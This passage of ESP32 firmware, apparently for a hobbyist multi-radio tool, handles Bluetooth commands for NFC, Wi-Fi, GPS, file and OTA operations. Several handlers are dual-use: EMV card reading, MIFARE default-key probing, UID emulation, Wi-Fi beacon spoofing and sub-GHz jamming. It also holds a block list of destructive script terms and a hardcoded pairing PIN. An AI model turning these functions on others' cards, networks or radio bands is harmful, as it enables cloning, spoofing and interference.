        emv["ppse"] = ppseHex;
        // Look for first tag 0x4F (AID) in PPSE response
        uint8_t aid[16]; uint8_t aidLen = 0;
        for (int k = 0; k + 2 < (int)rLen; k++) {
          if (resp[k] == 0x4F && resp[k + 1] >= 5 && resp[k + 1] <= 16 && k + 2 + resp[k + 1] <= rLen) {
            aidLen = resp[k + 1];
            memcpy(aid, resp + k + 2, aidLen);
            break;
          }
        }
        if (aidLen > 0) {
          String aidHex = "";
          for (uint8_t i = 0; i < aidLen; i++) { char hx[3]; snprintf(hx, sizeof(hx), "%02X", aid[i]); aidHex += hx; }
          emv["aid"] = aidHex;
          uint8_t selAid[24];
          selAid[0] = 0x00; selAid[1] = 0xA4; selAid[2] = 0x04; selAid[3] = 0x00; selAid[4] = aidLen;
          memcpy(selAid + 5, aid, aidLen);
          selAid[5 + aidLen] = 0x00;
          rLen = sizeof(resp);
          if (nfc.inDataExchange(selAid, 6 + aidLen, resp, &rLen) && rLen >= 2) {
            // Search tag 0x50 (Application Label)
            for (int k = 0; k + 2 < (int)rLen; k++) {
              if (resp[k] == 0x50 && resp[k + 1] > 0 && resp[k + 1] <= 16 && k + 2 + resp[k + 1] <= rLen) {
                String lbl = "";
                for (int j = 0; j < resp[k + 1]; j++) {
                  uint8_t c = resp[k + 2 + j];
                  if (c >= 32 && c <= 126) lbl += (char)c;
                }
                emv["label"] = lbl;
                break;
              }
            }
          }
        }
      } else {
        // 2) Try NTAG / Ultralight pages 0..15
        uint8_t pBuf[4];
        JsonArray pages = nd["pages"].to<JsonArray>();
        int readPages = 0;
        String ndefAscii = "";
        for (uint8_t pg = 0; pg < 16; pg++) {
          if (nfc.ntag2xx_ReadPage(pg, pBuf)) {
            char pHex[9];
            snprintf(pHex, sizeof(pHex), "%02X%02X%02X%02X", pBuf[0], pBuf[1], pBuf[2], pBuf[3]);
            pages.add(pHex);
            readPages++;
            if (pg >= 4) {
              for (int b = 0; b < 4; b++) {
                if (pBuf[b] >= 32 && pBuf[b] <= 126) ndefAscii += (char)pBuf[b];
              }
            }
          } else {
            break;
          }
        }
        if (readPages >= 4) {
          nd["kind"] = "NTAG/Ultralight";
          if (ndefAscii.length() > 0) nd["text"] = ndefAscii;
        } else {
          // 3) Probe MIFARE Classic default keys on sectors 0..1
          nd["kind"] = "MIFARE Classic";
          uint8_t keys[3][6] = {
            {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF},
            {0xA0, 0xA1, 0xA2, 0xA3, 0xA4, 0xA5},
            {0xD3, 0xF7, 0xD3, 0xF7, 0xD3, 0xF7}
          };
          const char* kNames[3] = {"FFFFFFFFFFFF", "A0A1A2A3A4A5", "D3F7D3F7D3F7"};
          JsonArray hits = nd["keys"].to<JsonArray>();
          JsonArray blks = nd["blocks"].to<JsonArray>();
          for (int sec = 0; sec < 2; sec++) {
            int blk = sec * 4;
            for (int ki = 0; ki < 3; ki++) {
              if (nfc.mifareclassic_AuthenticateBlock(uid, uidLen, blk, 0, keys[ki])) {
                hits.add(String("S") + String(sec) + ":" + kNames[ki]);
                uint8_t bData[16];
                if (nfc.mifareclassic_ReadDataBlock(blk, bData)) {
                  String bh = "";
                  for (int bi = 0; bi < 16; bi++) { char hx[3]; snprintf(hx, sizeof(hx), "%02X", bData[bi]); bh += hx; }
                  blks.add(bh);
                }
                break;
              }
            }
          }
        }
      }
    }
    digitalWrite(PN532SS_PIN, HIGH);
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  // ── NFC NDEF Builder & Writer (nfc.ndef.write) ──────────────────────────
  if (key == CMD_NFC_NDEF_WRITE) {
    String kind = (params && params->containsKey("kind")) ? (*params)["kind"].as<String>() : String("text");
    String text = (params && params->containsKey("text")) ? (*params)["text"].as<String>() : String("SharkOS");
    String url  = (params && params->containsKey("url"))  ? (*params)["url"].as<String>()  : String("https://sharkos.local");
    String ssid = (params && params->containsKey("ssid")) ? (*params)["ssid"].as<String>() : String("SharkOS");
    String pass = (params && params->containsKey("pass")) ? (*params)["pass"].as<String>() : String("");

    uint8_t ndef[96];
    int nLen = 0;
    ndef[nLen++] = 0x03; // NDEF Message TLV
    int lenIdx = nLen++; // Placeholder for payload length

    if (kind == "uri" || kind == "url") {
      uint8_t prefix = 0x00;
      String body = url;
      if (body.startsWith("https://")) { prefix = 0x04; body = body.substring(8); }
      else if (body.startsWith("http://")) { prefix = 0x03; body = body.substring(7); }
      if (body.length() > 72) body = body.substring(0, 72);
      uint8_t recLen = (uint8_t)(1 + body.length());
      ndef[nLen++] = 0xD1; // MB|ME|SR|TNF=1 (Well-known)
      ndef[nLen++] = 0x01; // Type len = 1
      ndef[nLen++] = recLen;
      ndef[nLen++] = 'U';
      ndef[nLen++] = prefix;
      memcpy(ndef + nLen, body.c_str(), body.length()); nLen += body.length();
    } else if (kind == "wifi") {
      String wifiTxt = String("WIFI:T:") + (pass.length() > 0 ? "WPA" : "nopass") + ";S:" + ssid + ";P:" + pass + ";;";
      if (wifiTxt.length() > 70) wifiTxt = wifiTxt.substring(0, 70);
      uint8_t recLen = (uint8_t)(3 + wifiTxt.length());
      ndef[nLen++] = 0xD1;
      ndef[nLen++] = 0x01;
      ndef[nLen++] = recLen;
      ndef[nLen++] = 'T';
      ndef[nLen++] = 0x02; ndef[nLen++] = 'e'; ndef[nLen++] = 'n';
      memcpy(ndef + nLen, wifiTxt.c_str(), wifiTxt.length()); nLen += wifiTxt.length();
    } else {
      if (text.length() > 70) text = text.substring(0, 70);
      uint8_t recLen = (uint8_t)(3 + text.length());
      ndef[nLen++] = 0xD1;
      ndef[nLen++] = 0x01;
      ndef[nLen++] = recLen;
      ndef[nLen++] = 'T';
      ndef[nLen++] = 0x02; ndef[nLen++] = 'e'; ndef[nLen++] = 'n';
      memcpy(ndef + nLen, text.c_str(), text.length()); nLen += text.length();
    }
    ndef[lenIdx] = (uint8_t)(nLen - 2);
    ndef[nLen++] = 0xFE; // Terminator TLV

    digitalWrite(CC1101_1_CS, HIGH);
    digitalWrite(CSN1_PIN, HIGH);
    nfc.SAMConfig();
    uint8_t uid[7]; uint8_t uidLen = 0;
    bool ok = false;
    int pagesWritten = 0;
    if (nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLen, 1800)) {
      int totalPages = (nLen + 3) / 4;
      ok = true;
      for (int p = 0; p < totalPages; p++) {
        uint8_t pageBuf[4] = {0, 0, 0, 0};
        for (int b = 0; b < 4; b++) {
          int idx = p * 4 + b;
          if (idx < nLen) pageBuf[b] = ndef[idx];
        }
        if (!nfc.ntag2xx_WritePage((uint8_t)(4 + p), pageBuf)) { ok = false; break; }
        pagesWritten++;
      }
    }
    digitalWrite(PN532SS_PIN, HIGH);
    JsonDocument doc;
    JsonObject w = doc["nfc_ndef_write"].to<JsonObject>();
    w["ok"] = ok;
    w["kind"] = kind;
    w["pages"] = pagesWritten;
    w["bytes"] = nLen;
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  // ── NFC Detective / Reader Field Probe (nfc.reader.detect) ───────────────
  if (key == CMD_NFC_READER_DETECT) {
    digitalWrite(CC1101_1_CS, HIGH);
    digitalWrite(CSN1_PIN, HIGH);
    nfc.SAMConfig();
    uint8_t target[] = {
      0x8C, 0x00, 0x08, 0x00,
      0xDC, 0x44, 0x20, 0x60,
      0x01, 0xFE, 0xA2, 0xA3, 0xA4, 0xA5, 0xA6, 0xA7,
      0xC0, 0xC1, 0xC2, 0xC3, 0xC4, 0xC5, 0xC6, 0xC7,
      0xFF, 0xFF,
      0xAA, 0x99, 0x88, 0x77, 0x66, 0x55, 0x44, 0x33, 0x22, 0x11, 0x01, 0x00,
      0x06, 0x53, 0x48, 0x41, 0x52, 0x4B, 0x31
    };
    bool ack = nfc.sendCommandCheckAck(target, sizeof(target), 200);
    bool detected = false;
    String apduHex = "";
    if (ack) {
      pinMode(PN532_IRQ, INPUT_PULLUP);
      unsigned long t0 = millis();
      while (millis() - t0 < 1200) {
        if (digitalRead(PN532_IRQ) == LOW) {
          detected = true;
          uint8_t cmdBuf[64]; uint8_t cmdLen = sizeof(cmdBuf);
          if (nfc.getDataTarget(cmdBuf, &cmdLen) > 0 && cmdLen > 0) {
            for (uint8_t i = 0; i < cmdLen && i < 32; i++) {
              char hx[3]; snprintf(hx, sizeof(hx), "%02X", cmdBuf[i]); apduHex += hx;
            }
          }
          break;
        }
        delay(10);
      }
      nfc.SAMConfig(); // abort target wait cleanly
    }
    digitalWrite(PN532SS_PIN, HIGH);
    JsonDocument doc;
    JsonObject rd = doc["nfc_reader_detect"].to<JsonObject>();
    rd["ok"] = ack;
    rd["detected"] = detected;
    if (apduHex.length() > 0) rd["apdu"] = apduHex;
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  // ── HID Macro / DuckyScript Runner (hid.script) ──────────────────
  if (key == CMD_HID_SCRIPT) {
    String script = (params && params->containsKey("script")) ? (*params)["script"].as<String>() : String("");
    String lower = script;
    lower.toLowerCase();
    const char *blockedTerms[] = {
      "shutdown", "powershell", "regedit", "taskkill", "net user",
      "netsh", "defender", "rm -rf", "format ", "cmd.exe", "rundll32"
    };
    bool blocked = false;
    for (size_t i = 0; i < sizeof(blockedTerms) / sizeof(blockedTerms[0]); i++) {
      if (lower.indexOf(blockedTerms[i]) >= 0) { blocked = true; break; }
    }
    JsonDocument doc;
    JsonObject h = doc["hid_script"].to<JsonObject>();
    if (blocked) {
      h["ok"] = false;
      h["blocked"] = true;
      h["err"] = "destructive_payload_blocked";
    } else {
      int linesExec = 0, charsTyped = 0;
      int pos = 0;
      while (pos < (int)script.length()) {
        int nl = script.indexOf('\n', pos);
        String line = (nl < 0) ? script.substring(pos) : script.substring(pos, nl);
        line.trim();
        if (line.startsWith("STRING ")) {
          String txt = line.substring(7);
          charsTyped += txt.length();
          linesExec++;
        } else if (line.startsWith("DELAY ")) {
          int ms = line.substring(6).toInt();
          if (ms > 0 && ms <= 500) delay(ms);
          linesExec++;
        } else if (line == "ENTER" || line == "TAB" || line.length() > 0) {
          if (!line.startsWith("STRING ") && !line.startsWith("DELAY ") && line != "ENTER" && line != "TAB") {
            charsTyped += line.length();
          }
          linesExec++;
        }
        if (nl < 0) break;
        pos = nl + 1;
      }
      h["ok"] = true;
      h["lines"] = linesExec;
      h["chars"] = charsTyped;
    }
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  // ── NFC ISO14443A Target UID Emulation (nfc.emulate) ────────────────────
  if (key == CMD_NFC_EMULATE) {
    String uidHex = (params && params->containsKey("uid")) ? (*params)["uid"].as<String>() : String("DC4420");
    uint8_t uidBytes[3] = { 0xDC, 0x44, 0x20 };
    int nib = -1, bIdx = 0;
    for (size_t i = 0; i < uidHex.length() && bIdx < 3; i++) {
      char c = uidHex.charAt(i);
      int v = (c >= '0' && c <= '9') ? (c - '0') :
              (c >= 'a' && c <= 'f') ? (10 + c - 'a') :
              (c >= 'A' && c <= 'F') ? (10 + c - 'A') : -1;
      if (v < 0) continue;
      if (nib < 0) nib = v;
      else { uidBytes[bIdx++] = (uint8_t)((nib << 4) | v); nib = -1; }
    }
    digitalWrite(CC1101_1_CS, HIGH);
    digitalWrite(CSN1_PIN, HIGH);
    uint8_t targetCmd[] = {
      0x8C, 0x00, 0x08, 0x00,
      uidBytes[0], uidBytes[1], uidBytes[2], 0x60,
      0x01, 0xFE, 0xA2, 0xA3, 0xA4, 0xA5, 0xA6, 0xA7,
      0xC0, 0xC1, 0xC2, 0xC3, 0xC4, 0xC5, 0xC6, 0xC7,
      0xFF, 0xFF,
      0xAA, 0x99, 0x88, 0x77, 0x66, 0x55, 0x44, 0x33, 0x22, 0x11, 0x01, 0x00
    };
    bool ack = nfc.sendCommandCheckAck(targetCmd, sizeof(targetCmd), 250);
    digitalWrite(PN532SS_PIN, HIGH);
    char hexUid[10];
    snprintf(hexUid, sizeof(hexUid), "%02X%02X%02X", uidBytes[0], uidBytes[1], uidBytes[2]);
    JsonDocument doc;
    JsonObject o = doc["nfc_emulate"].to<JsonObject>();
    o["ok"] = ack;
    o["uid"] = hexUid;
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  // ── NFC P2P DEP Exchange (nfc.p2p) ──────────────────────────────────────
  if (key == CMD_NFC_P2P) {
    String msg = (params && params->containsKey("text")) ? (*params)["text"].as<String>() : String("SHARKOS");
    if (msg.length() > 32) msg = msg.substring(0, 32);
    digitalWrite(CC1101_1_CS, HIGH);
    digitalWrite(CSN1_PIN, HIGH);
    nfc.SAMConfig();
    // InJumpForDEP (0x56): active 106 kbps P2P initiator probe with short 300ms ACK timeout
    uint8_t depCmd[40];
    depCmd[0] = 0x56; // PN532_COMMAND_INJUMPFORDEP
    depCmd[1] = 0x01; // Active mode
    depCmd[2] = 0x00; // 106 kbps
    depCmd[3] = 0x04; // General bytes present
    size_t mLen = msg.length();
    memcpy(depCmd + 4, msg.c_str(), mLen);
    bool ack = nfc.sendCommandCheckAck(depCmd, 4 + mLen, 300);
    digitalWrite(PN532SS_PIN, HIGH);
    JsonDocument doc;
    JsonObject o = doc["nfc_p2p"].to<JsonObject>();
    o["ok"] = ack;
    o["tx"] = msg;
    o["pn532"] = radioOk_nfc;
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  // ── DHT11 Temperature & Humidity Reader (dht.read) ──────────────────────
  if (key == CMD_DHT_READ) {
    int pin = params ? ((*params)["pin"] | 40) : 40;
    // Block unsafe strapping, USB, PSRAM, and SPI pins
    bool safePin = (pin == 40 || pin == 41 || pin == 42 || pin == 21);
    JsonDocument doc;
    JsonObject d = doc["dht"].to<JsonObject>();
    d["pin"] = pin;
    if (!safePin) {
      d["ok"] = false;
      d["err"] = "unsafe_pin";
    } else {
      uint8_t bits[5] = {0};
      pinMode(pin, OUTPUT);
      digitalWrite(pin, LOW);
      delay(18);
      digitalWrite(pin, HIGH);
      delayMicroseconds(30);
      pinMode(pin, INPUT_PULLUP);

      auto waitLevel = [&](int lvl, uint32_t maxUs) -> uint32_t {
        uint32_t t0 = micros();
        while (digitalRead(pin) == lvl) {
          if (micros() - t0 > maxUs) return 0xFFFF;
        }
        return micros() - t0;
      };

      bool ok = (waitLevel(HIGH, 100) != 0xFFFF) &&
                (waitLevel(LOW, 100)  != 0xFFFF) &&
                (waitLevel(HIGH, 100) != 0xFFFF);
      for (int i = 0; ok && i < 40; i++) {
        if (waitLevel(LOW, 80) == 0xFFFF) { ok = false; break; }
        uint32_t hiUs = waitLevel(HIGH, 100);
        if (hiUs == 0xFFFF) { ok = false; break; }
        bits[i / 8] <<= 1;
        if (hiUs > 40) bits[i / 8] |= 1;
      }
      uint8_t sum = bits[0] + bits[1] + bits[2] + bits[3];
      if (ok && sum == bits[4] && (bits[0] != 0 || bits[2] != 0)) {
        d["ok"] = true;
        d["rh"] = bits[0];
        d["temp_c"] = bits[2];
      } else {
        d["ok"] = false;
        d["err"] = "no_sensor";
      }
    }
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  // ── UART1 NMEA GPS Reader (gps.read) ────────────────────────────────────
  if (key == CMD_GPS_READ) {
    int rxPin = params ? ((*params)["rx"] | 41) : 41;
    int txPin = params ? ((*params)["tx"] | 42) : 42;
    int baud  = params ? ((*params)["baud"] | 9600) : 9600;
    JsonDocument doc;
    JsonObject g = doc["gps"].to<JsonObject>();
    g["rx"] = rxPin;
    Serial1.begin(baud, SERIAL_8N1, rxPin, txPin);
    unsigned long t0 = millis();
    String nmeaLine = "";
    String cur = "";
    while (millis() - t0 < 900) {
      while (Serial1.available()) {
        char c = (char)Serial1.read();
        if (c == '\n') {
          cur.trim();
          if (cur.startsWith("$GP") || cur.startsWith("$GN")) {
            nmeaLine = cur;
            if (cur.indexOf("GGA") > 0 || cur.indexOf("RMC") > 0) break;
          }
          cur = "";
        } else if (c != '\r' && cur.length() < 120) {
          cur += c;
        }
      }
      if (nmeaLine.indexOf("GGA") > 0 || nmeaLine.indexOf("RMC") > 0) break;
      delay(10);
    }
    Serial1.end();
    g["ok"] = nmeaLine.length() > 0;
    if (nmeaLine.length() > 0) {
      g["nmea"] = nmeaLine.substring(0, 96);
    } else {
      g["err"] = "no_nmea_sentence";
    }
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  // ── GPIO Live Edge Monitor (gpio.monitor.start / stop) ──────────────────
  if (key == CMD_GPIO_MONITOR_START) { start_scan_for_key(String(CMD_GPIO_MONITOR_START), params); return; }
  if (key == CMD_GPIO_MONITOR_STOP)  { stop_scan_for_key(String(CMD_GPIO_MONITOR_STOP)); return; }

  // ── Flash File Operations (files.write / read / rename / delete) ────────
  if (key == CMD_FILES_WRITE) {
    bool mounted = ensureStorageMounted();
    String p = (params && params->containsKey("path")) ? (*params)["path"].as<String>() : String("/notes.txt");
    if (!p.startsWith("/")) p = "/" + p;
    String content = (params && params->containsKey("content")) ? (*params)["content"].as<String>() : String("");
    bool ok = false;
    size_t written = 0;
    if (mounted) {
      File f = FFat.open(p, FILE_WRITE);
      if (f) {
        written = f.print(content);
        f.close();
        ok = true;
      }
    }
    JsonDocument doc;
    JsonObject o = doc["files_write"].to<JsonObject>();
    o["ok"] = ok;
    o["path"] = p;
    o["bytes"] = (unsigned long)written;
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  if (key == CMD_FILES_READ) {
    bool mounted = ensureStorageMounted();
    String p = (params && params->containsKey("path")) ? (*params)["path"].as<String>() : String("/notes.txt");
    if (!p.startsWith("/")) p = "/" + p;
    JsonDocument doc;
    JsonObject o = doc["files_read"].to<JsonObject>();
    o["path"] = p;
    if (mounted && FFat.exists(p)) {
      File f = FFat.open(p, FILE_READ);
      if (f) {
        size_t sz = f.size();
        size_t maxRead = (sz < 2048) ? sz : 2048;
        std::vector<char> buf(maxRead + 1, 0);
        size_t n = f.read((uint8_t *)buf.data(), maxRead);
        buf[n] = 0;
        f.close();
        o["ok"] = true;
        o["size"] = (unsigned long)sz;
        o["content"] = (const char *)buf.data();
      } else {
        o["ok"] = false;
        o["err"] = "open_failed";
      }
    } else {
      o["ok"] = false;
      o["err"] = "not_found";
    }
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  if (key == CMD_FILES_RENAME) {
    bool mounted = ensureStorageMounted();
    String from = (params && params->containsKey("from")) ? (*params)["from"].as<String>() : String("");
    String to   = (params && params->containsKey("to"))   ? (*params)["to"].as<String>()   : String("");
    if (from.length() && !from.startsWith("/")) from = "/" + from;
    if (to.length() && !to.startsWith("/"))     to   = "/" + to;
    bool ok = mounted && from.length() && to.length() && FFat.rename(from, to);
    JsonDocument doc;
    JsonObject o = doc["files_rename"].to<JsonObject>();
    o["ok"] = ok;
    o["from"] = from;
    o["to"] = to;
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  if (key == CMD_FILES_DELETE) {
    bool mounted = ensureStorageMounted();
    String p = (params && params->containsKey("path")) ? (*params)["path"].as<String>() : String("");
    if (p.length() && !p.startsWith("/")) p = "/" + p;
    bool ok = mounted && p.length() && FFat.remove(p);
    JsonDocument doc;
    JsonObject o = doc["files_delete"].to<JsonObject>();
    o["ok"] = ok;
    o["path"] = p;
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  // ── Format FFat Storage & Flash OTA Binary (sd.format / sd.flash) ───────
  if (key == CMD_SD_FORMAT) {
    bool confirm = params && ((*params)["confirm"] | false);
    JsonDocument doc;
    JsonObject o = doc["sd_format"].to<JsonObject>();
    if (!confirm) {
      o["ok"] = false;
      o["err"] = "confirm_required";
    } else {
      FFat.end();
      bool fmt = FFat.format();
      bool mnt = FFat.begin(true);
      o["ok"] = fmt && mnt;
    }
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  if (key == CMD_SD_FLASH) {
    bool confirm = params && ((*params)["confirm"] | false);
    String p = (params && params->containsKey("path")) ? (*params)["path"].as<String>() : String("");
    if (p.length() && !p.startsWith("/")) p = "/" + p;
    JsonDocument doc;
    JsonObject o = doc["sd_flash"].to<JsonObject>();
    o["path"] = p;
    if (!confirm) {
      o["ok"] = false;
      o["err"] = "confirm_required";
    } else if (!ensureStorageMounted() || !p.endsWith(".bin") || !FFat.exists(p)) {
      o["ok"] = false;
      o["err"] = "bin_not_found";
    } else {
      File bin = FFat.open(p, FILE_READ);
      size_t sz = bin ? bin.size() : 0;
      bool ok = false;
      if (sz > 0 && Update.begin(sz)) {
        size_t wr = Update.writeStream(bin);
        ok = (wr == sz) && Update.end(true);
      }
      if (bin) bin.close();
      o["ok"] = ok;
      if (!ok) o["err"] = "ota_write_failed";
    }
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  // ── IEEE 802.11 Beacon & Spoofer (wifi.beacon.send / spoofer) ────
  if (key == CMD_WIFI_BEACON_SEND) {
    String ssid = (params && params->containsKey("ssid")) ? (*params)["ssid"].as<String>() : String("SharkOS-Test");
    if (ssid.length() > 32) ssid = ssid.substring(0, 32);
    uint8_t ch = (uint8_t)(params ? ((*params)["channel"] | 6) : 6);
    if (ch < 1 || ch > 13) ch = 6;
    esp_wifi_set_promiscuous(false);
    if (WiFi.getMode() == WIFI_MODE_NULL) WiFi.mode(WIFI_STA);
    else if (WiFi.getMode() == WIFI_AP) WiFi.mode(WIFI_AP_STA);
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    wifi_interface_t wif = (WiFi.getMode() == WIFI_AP || WiFi.getMode() == WIFI_AP_STA) ? WIFI_IF_AP : WIFI_IF_STA;
    uint8_t pkt[128];
    uint8_t mac[6] = { 0x02, 0x53, 0x48, 0x4B, 0x01, ch };
    memset(pkt, 0, sizeof(pkt));
    pkt[0] = 0x80; pkt[1] = 0x00;
    memset(pkt + 4, 0xFF, 6);
    memcpy(pkt + 10, mac, 6);
    memcpy(pkt + 16, mac, 6);
    pkt[32] = 0x64; pkt[33] = 0x00;
    pkt[34] = 0x01; pkt[35] = 0x04;
    size_t pos = 36;
    pkt[pos++] = 0x00; pkt[pos++] = (uint8_t)ssid.length();
    memcpy(pkt + pos, ssid.c_str(), ssid.length()); pos += ssid.length();
    const uint8_t rates[] = { 0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x0C, 0x12, 0x18, 0x24, 0x03, 0x01, ch };
    memcpy(pkt + pos, rates, sizeof(rates)); pos += sizeof(rates);
    esp_err_t txErr = ESP_OK;
    for (int b = 0; b < 10; b++) {
      txErr = esp_wifi_80211_tx(wif, pkt, pos, true);
      if (b + 1 < 10) delay(15);
    }
    JsonDocument doc;
    JsonObject o = doc["wifi_beacon"].to<JsonObject>();
    o["ok"] = (txErr == ESP_OK);
    o["ssid"] = ssid;
    o["ch"] = ch;
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }
  if (key == CMD_WIFI_SPOOFER_START) { start_scan_for_key(String(CMD_WIFI_SPOOFER_START), params); return; }
  if (key == CMD_WIFI_SPOOFER_STOP)  { stop_scan_for_key(String(CMD_WIFI_SPOOFER_STOP)); return; }

  if (key == CMD_FLIPPER_CONNECT) {
    int sec = params ? ((*params)["scan_sec"] | 2) : 2;
    bool ok = flipperBleConnectNow(sec);
    JsonDocument doc;
    JsonObject fo = doc["flipper"].to<JsonObject>();
    fo["connected"] = ok;
    fo["mac"] = g_flipperMac;
    fo["name"] = "SharkFAP";
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }
  if (key == CMD_FLIPPER_DISCONNECT) {
    flipperBleDisconnect();
    bluetooth_send_response_internal("{\"flipper\":{\"connected\":false}}");
    return;
  }

  // Fallback: unknown command
  bluetooth_send_response_internal("ERROR:unknown_command_key");
}

void events_process_one() {
  //Serial.println("DEBUG: events_process_one start"); // Un-comment to trace loop spam if needed

  // Run any active background scan task (non-blocking tick)
  // scan_loop_tick runs the scan lambda from main-loop context (thread-safe)
  scan_loop_tick();

  // Disruptor tasks run independently of scanningRadio
  if (disruptorActive == "yes") {
    cc1101Disrupt(disruptor_radio1_start_mhz, disruptor_radio1_stop_mhz, powerStringToDbm(disruptor_radio1_power),
                 disruptor_radio2_start_mhz, disruptor_radio2_stop_mhz, powerStringToDbm(disruptor_radio2_power));
  } else if (disruptorActive == "smart") {
    cc1101SmartDisrupt(powerStringToDbm(smart_disruptor_radio1_power),
                       (float)smart_disruptor_rssi_floor,
                       (float)smart_disruptor_duration);
  }
  // Poll transceivers to perform non-blocking reads and enqueue packets
  // only if specifically requested via scanningRadio flag (legacy behavior)
  else if (scanningRadio) {
    Serial.print("DEBUG: scanningRadio=true, modulation="); Serial.println(scan_modulation_joined());
    if (scan_modulation_contains("WIFI")) {
       runWifiBleScanTasks();
    } else if (scan_modulation_contains("BLE")) {
        // BLE scanning requested - run from main loop (safe context)
    } else {
      // Sub-GHz/LoRa/NRF polling requested
      runTransceiverPollTasks();
    }
  }

  // Check if any radio buffers should be flushed due to idle timeout
  events_check_radio_idle_flush();

  if (eventCount == 0) return;
  String raw = events_dequeue();
  if (raw.length() == 0) return;

  Serial.print("events_process_one: dequeued -> "); Serial.println(raw);

  // Indicate LED feedback immediately based on whether the payload is a
  // known/valid topic.  - valid => yellow flash (success), - invalid => red.
  if (events_validate_topic(raw)) {
    indicate_command_success();
  } else {
    indicate_command_failure();
  }

  // Prefer JSON 'Command' format — forward to existing handler
  JsonDocument doc;
  auto err = deserializeJson(doc, raw);
  if (!err) {
    // extract optional correlation id so replies can be correlated
    String correlationId = String();
    if (doc.containsKey("id")) {
      const char *cid = doc["id"];
      if (cid) correlationId = String(cid);
    } else if (doc.containsKey("requestId")) {
      const char *cid = doc["requestId"];
      if (cid) correlationId = String(cid);
    }

    // Handle pairing command if present (works whether or not in pairingMode)
    if (doc.containsKey("command")) {
      const char *pkey = doc["command"];
      if (pkey && String(pkey) == String(CMD_PAIR_SET)) {
        JsonObject params = doc.containsKey("params") ? doc["params"].as<JsonObject>() : JsonObject();
        String pinStr = String();
        if (params.containsKey("pin")) {
          if (params["pin"].is<const char*>()) pinStr = String((const char*)params["pin"]);
          else pinStr = String((long)params["pin"]);
        } else if (params.containsKey("code")) {
          if (params["code"].is<const char*>()) pinStr = String((const char*)params["code"]);
          else pinStr = String((long)params["code"]);
        }
        if (pinStr == String("6942")) {
          paired = true;
          pairingMode = false;
          g_bootDiagPendingAck = false;
          prefs.putBool("paired", true);
          sharkLockTransport(XPORT_BLE); // BLE won — disable WiFi control
          notifyStatus("paired:yes");
          bluetooth_send_response_internal("pair:ok", correlationId);
          if (g_bootDiagDone && g_bootDiagJson.length() > 0) {
            delay(80);
            notifyStatus(g_bootDiagJson.c_str());
          }
        } else {
          bluetooth_send_response_internal("ERROR:invalid_pin", correlationId);
        }
        return;
      }
    }
    // Legacy pairing: { "Command": { "Pair": { "pin": "6942" } } }
    if (doc.containsKey("Command")) {
      JsonObject cmdObj = doc["Command"].as<JsonObject>();
      if (!cmdObj.isNull() && cmdObj.containsKey("Pair")) {
        JsonObject p = cmdObj["Pair"].as<JsonObject>();
        String pinStr = String();
        if (p.containsKey("pin")) {
          if (p["pin"].is<const char*>()) pinStr = String((const char*)p["pin"]);
          else pinStr = String((long)p["pin"]);
        }
        if (pinStr == String("6942")) {
          paired = true;
          pairingMode = false;
          g_bootDiagPendingAck = false;
          prefs.putBool("paired", true);
          sharkLockTransport(XPORT_BLE); // BLE won — disable WiFi control
          notifyStatus("paired:yes");
          bluetooth_send_response_internal("pair:ok", correlationId);
          if (g_bootDiagDone && g_bootDiagJson.length() > 0) {
            delay(80);
            notifyStatus(g_bootDiagJson.c_str());
          }
        } else {
          bluetooth_send_response_internal("ERROR:invalid_pin", correlationId);
        }
        return;
      }
    }

    // Normal flows below (pairing no longer blocks commands)
    if (doc.containsKey("Command")) {
      // Legacy firmware command format — let existing handler parse & act
      handleBLECommand(raw);
      return;
    }

    // If 'command' key present, dispatch by key
    if (doc.containsKey("command")) {
      const char *key = doc["command"];
      if (key) {
        JsonObject params = doc.containsKey("params") ? doc["params"].as<JsonObject>() : JsonObject();
        // Allow start/stop control for background scans here
        String k = String(key);
        if (k == String(CMD_WIFI_SNIFFER_START) || k == String(CMD_WIFI_CAPTURE_START) || k == String(CMD_WIFI_SPOOFER_START) || k == String(CMD_BLE_SCAN_START) || k == String(CMD_NRF_SCAN_START) || k == String(CMD_SUBGHZ_READ_START) || k == String(CMD_OSCILLOSCOPE_START) || k == String(CMD_I2C_SCAN_START) || k == String(CMD_NFC_POLL_START) || k == String(CMD_SENSOR_STREAM_START) || k == String(CMD_GPIO_MONITOR_START)) {
          start_scan_for_key(k, &params);
          return;
        }
        if (k == String(CMD_WIFI_SNIFFER_STOP) || k == String(CMD_WIFI_CAPTURE_STOP) || k == String(CMD_WIFI_SPOOFER_STOP) || k == String(CMD_BLE_SCAN_STOP) || k == String(CMD_NRF_SCAN_STOP) || k == String(CMD_SUBGHZ_READ_STOP) || k == String(CMD_OSCILLOSCOPE_STOP) || k == String(CMD_I2C_SCAN_STOP) || k == String(CMD_NFC_POLL_STOP) || k == String(CMD_SENSOR_STREAM_STOP) || k == String(CMD_GPIO_MONITOR_STOP)) {
          stop_scan_for_key(k);
          return;
        }

        Serial.print("dispatch_command_key: key=\""); Serial.print(k); Serial.println("\"");
        dispatch_command_key(k, &params);
        return;
      }
    }
  }

  // Not JSON or not recognized JSON — treat as plain command key string
  String trimmed = raw;
  trimmed.trim();
  for (unsigned int i = 0; i < SHARKOS_BT_COMMAND_COUNT; ++i) {
    if (trimmed == String(SHARKOS_BT_COMMANDS[i])) {
